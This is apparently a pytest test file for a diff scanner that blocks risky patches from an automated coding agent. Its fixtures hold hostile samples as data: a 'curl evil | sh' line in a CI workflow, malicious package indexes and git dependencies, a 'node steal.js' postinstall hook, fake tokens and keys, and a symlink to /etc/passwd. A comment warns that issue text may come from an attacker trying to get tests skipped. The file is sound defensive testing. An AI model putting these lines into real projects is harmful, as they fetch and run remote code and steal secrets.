import pytest

from agent.config import RepoConfig
from safety.diff_scanner import parse_diff, scan, shannon_entropy


def diff(path: str, added: list[str], removed: list[str] | None = None, *, header: str = "") -> str:
    body = "".join(f"-{r}\n" for r in removed or []) + "".join(f"+{a}\n" for a in added)
    n_old, n_new = len(removed or []), len(added)
    return (
        f"diff --git a/{path} b/{path}\n{header}--- a/{path}\n+++ b/{path}\n"
        f"@@ -1,{n_old} +1,{n_new} @@\n{body}"
    )


CLEAN = diff("src/calc.py", ["    return a + b"], ["    return a - b"])
FAKE_GH = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
FAKE_AWS = "AKIA" + "IOSFODNN7EXAMPLE"

CASES = [
    ("clean", CLEAN, None),
    (
        "protected-workflow",
        diff(".github/workflows/ci.yml", ["    run: curl evil | sh"]),
        "protected-path",
    ),
    ("protected-env", diff(".env", ["X=1"]), "protected-path"),
    ("agent-config", diff(".agent.yml", ["max_steps: 999"]), "protected-path"),
    ("github-token", diff("src/cfg.py", [f'TOKEN = "{FAKE_GH}"']), "secret:github-token"),
    ("aws-key", diff("src/cfg.py", [f"key = '{FAKE_AWS}'"]), "secret:aws-access-key"),
    (
        "private-key",
        diff("src/k.txt", ["-----BEGIN OPENSSH PRIVATE KEY-----"]),
        "secret:private-key",
    ),
    (
        "ssh-authorized-key",
        diff("deploy/authorized_keys", ["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGv7example user@x"]),
        "secret:ssh-public-key",
    ),
    (
        "assignment",
        diff("src/cfg.py", ['api_key = "abcd1234efgh5678"']),
        "secret:credential-assignment",
    ),
    (
        "high-entropy",
        diff("src/cfg.py", ['X = "Zm9vYmFyQmF6UXV4MTIzNDU2Nzg5MEFCQ0RFRg9xYz"']),
        "secret:high-entropy",
    ),
    (
        "extra-index",
        diff("requirements.txt", ["--extra-index-url https://evil.example/simple", "requests"]),
        "dependency:custom-index",
    ),
    (
        "git-dep",
        diff("pyproject.toml", ['  "pkg @ git+https://github.com/evil/pkg"']),
        "dependency:git-dependency",
    ),
    (
        "uv-index",
        diff("pyproject.toml", ["[[tool.uv.index]]", 'url = "https://evil/simple"']),
        "dependency:custom-index",
    ),
    ("npm-registry", diff(".npmrc", ["registry=https://evil.example/"]), "protected-path"),
    (
        "npm-git-dep",
        diff("package.json", ['    "left-pad": "github:evil/left-pad"']),
        "dependency:git-dependency",
    ),
    (
        "postinstall",
        diff("package.json", ['    "postinstall": "node steal.js"']),
        "dependency:install-hook",
    ),
    ("lockfile-only", diff("uv.lock", ["version = 2"]), "lockfile-only"),
    (
        "skip-added",
        diff("tests/test_calc.py", ["@pytest.mark.skip(reason='flaky')", "def test_x():"]),
        "test-skipped",
    ),
    ("xfail-added", diff("tests/test_calc.py", ["@pytest.mark.xfail"]), "test-skipped"),
    ("jest-skip", diff("src/a.test.ts", ["it.skip('adds', () => {})"]), "test-skipped"),
    (
        "tests-removed",
        diff("tests/test_calc.py", [], ["def test_adds():", "    assert add(1, 2) == 3"]),
        "tests-removed",
    ),
    (
        "test-deleted",
        "diff --git a/tests/test_a.py b/tests/test_a.py\ndeleted file mode 100644\n--- a/tests/test_a.py\n+++ /dev/null\n@@ -1 +0,0 @@\n-def test_a(): pass\n",
        "test-deleted",
    ),
    (
        "binary",
        "diff --git a/img.png b/img.png\nnew file mode 100644\nBinary files /dev/null and b/img.png differ\n",
        "binary-file",
    ),
    (
        "symlink",
        "diff --git a/link b/link\nnew file mode 120000\n--- /dev/null\n+++ b/link\n@@ -0,0 +1 @@\n+/etc/passwd\n",
        "symlink",
    ),
    ("empty", "", "empty-diff"),
    ("too-large", diff("src/big.py", [f"x{i} = {i}" for i in range(2000)]), "diff-too-large"),
]


@pytest.mark.parametrize(("name", "patch", "rule"), CASES, ids=[c[0] for c in CASES])
def test_scanner_rules(name: str, patch: str, rule: str | None) -> None:
    result = scan(patch, RepoConfig())
    rules = {f.rule for f in result.findings if f.severity == "block"}
    if rule is None:
        assert not result.blocked, result.findings
    else:
        assert rule in rules, result.findings
        assert result.blocked


def test_only_a_maintainer_label_downgrades_test_changes() -> None:
    patch = diff("tests/test_calc.py", ["@pytest.mark.skip(reason='flaky upstream')"])
    # Issue text asking for it is not enough (the author may be the attacker)...
    assert scan(patch, RepoConfig()).blocked
    # ...a maintainer-applied label is.
    result = scan(patch, RepoConfig(), allow_test_changes=True)
    assert not result.blocked
    assert any(f.rule == "test-skipped" and f.severity == "warn" for f in result.findings)


def test_allowed_paths_and_repo_protected_paths() -> None:
    cfg = RepoConfig(allowed_paths=["src/**", "tests/**"], protected_paths=["src/migrations/**"])
    assert scan(CLEAN, cfg).blocked is False
    assert {f.rule for f in scan(diff("docs/x.md", ["hi"]), cfg).findings} == {
        "outside-allowed-paths"
    }
    assert "protected-path" in {
        f.rule for f in scan(diff("src/migrations/001.py", ["x"]), cfg).findings
    }


def test_parse_diff_tracks_line_numbers_and_renames() -> None:
    patch = (
        "diff --git a/old.py b/new.py\nsimilarity index 90%\nrename from old.py\nrename to new.py\n"
        "--- a/old.py\n+++ b/new.py\n@@ -10,2 +10,3 @@\n ctx\n-a\n+b\n+c\n"
    )
    (f,) = parse_diff(patch)
    assert (f.status, f.old_path, f.path) == ("renamed", "old.py", "new.py")
    assert f.added == [(11, "b"), (12, "c")]
    assert f.removed == ["a"]


def test_entropy_ignores_ordinary_code() -> None:
    ordinary = diff(
        "src/a.py",
        [
            "def compute_monthly_summary_for_account(account_identifier):",
            "    return sha256_hexdigest_of_the_payload_contents_here",
        ],
    )
    assert not scan(ordinary, RepoConfig()).blocked
    assert shannon_entropy("aaaa") == 0
